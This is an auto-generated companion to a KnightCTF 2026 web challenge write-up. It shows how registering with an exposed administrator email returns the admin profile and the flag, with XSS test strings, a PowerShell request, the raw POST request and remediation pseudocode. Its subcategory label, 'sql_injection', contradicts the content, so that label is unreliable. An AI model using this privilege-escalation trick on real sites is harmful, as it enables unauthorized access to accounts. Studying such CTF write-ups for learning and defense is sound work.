# kWAPTA Giveaway - Web Challenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B2F0567B4CD0244C`
> Repository: umair-aziz025/CTF_WRITEUPS
> Original path: KnightCTF 2026/writeups/WEB_kWAPTA_Giveaway.md
> Source: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/KnightCTF%202026/writeups/WEB_kWAPTA_Giveaway.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** KnightCTF 2026
**Difficulty:** 

## Description

Challenge: kWAPTA Giveaway Category: Web Security

## Concept

Challenge: kWAPTA Giveaway Category: Web Security

## Objective

Reproduce the documented solution for kWAPTA Giveaway - Web Challenge and recover the flag.

## Prerequisites

- PowerShell (Invoke-WebRequest) Web Browser Manual testing

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Portal Structure
- Testing the Registration Form
- The Breakthrough: IDOR Discovery
- Step 1: Register with Admin Email

## Tools

file

## Phases

### analysis: Portal Structure

Perform the documented Portal Structure step.

Documented artifact:
http://{target_ip}:8765/
├── index.html (Welcome page)
└── portal.php
    ├── ?page=home (Main page)
    ├── ?page=register (Registration form)
    └── ?page=profile (User profile)

### analysis: Testing the Registration Form

The registration form accepts two inputs: Full name (text field) Email address (email field) Initial tests showed that both fields properly escape HTML/JavaScript, preventing XSS attacks:

```bash
# XSS attempt in name field
Name: alert(1)
Result: &lt;script&gt;alert(1)&lt;/script&gt; (Properly encoded)

# XSS attempt in email field
Email: 
Result: &lt;img src=x onerror=alert(1)&gt; (Properly encoded)
```

### recon: The Breakthrough: IDOR Discovery

The support section on the home page revealed the administrator's email: This led to testing an IDOR (Insecure Direct Object Reference) vulnerability: What happens when we register using the admin's email?

**Expected:** If you run into any issues with your account, please contact 
the portal administrator at admin@knightsquad.academy

### analysis: Step 1: Register with Admin Email

Using PowerShell to test the theory:

```bash
$session = New-Object Microsoft.PowerShell.Commands.WebRequestSession
$body = @{
    name='Test User'
    email='admin@knightsquad.academy'
}
$response = Invoke-WebRequest -Uri "http://{target_ip}:8765/portal.php?page=register" `
    -Method POST -Body $body -WebSession $session -UseBasicParsing
```

### exploitation: Solution

Final Payload: Response reveals:

Documented artifact:
POST /portal.php?page=register HTTP/1.1
Host: {target_ip}:8765
Content-Type: application/x-www-form-urlencoded

name=anything&email=admin@knightsquad.academy

### exploitation: Solution (command 2)

Final Payload: Response reveals:

Documented artifact:

    Profile
    Administrator
    
        Requested Student ID:
        STU-557309
    
    
        Name: Admin
    
    
        Email: admin@knightsquad.academy
    
    
        Role: Portal Administrator
    
    
    Internal Note
    Flag: <REDACTED_FLAG>

### flag_recovery: Flag

Perform the documented Flag step.

Documented artifact:
<REDACTED_FLAG>

### analysis: Remediation

Perform the documented Remediation step.

```php
// Vulnerable code (pseudocode)
if ($_POST['email'] == ADMIN_EMAIL) {
    display_profile(admin_profile);  // ❌ No auth check!
}

// Secure code (pseudocode)
if ($_POST['email'] == ADMIN_EMAIL) {
    if (current_user_role() == 'admin') {  // ✅ Verify authorization
        display_profile(admin_profile);
    } else {
        display_error("Access denied");
    }
}
```

## Lessons Learned

- Authorization vs Authentication: The application authenticates the session but fails to authorize access to admin-only resources 2.
- IDOR Prevention: Always verify that the current user has permission to access the requested resource 3.
- Email Disclosure: Publicly displaying admin email addresses can facilitate IDOR attacks 4.
- Principle of Least Privilege: Users should only access resources they own

## Source

- Repository: `umair-aziz025/CTF_WRITEUPS`
- Path: `KnightCTF 2026/writeups/WEB_kWAPTA_Giveaway.md`
- Commit: `6146a7dc24011d0b95b3d937eafbe2cd343c24d8`
- URL: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/KnightCTF%202026/writeups/WEB_kWAPTA_Giveaway.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
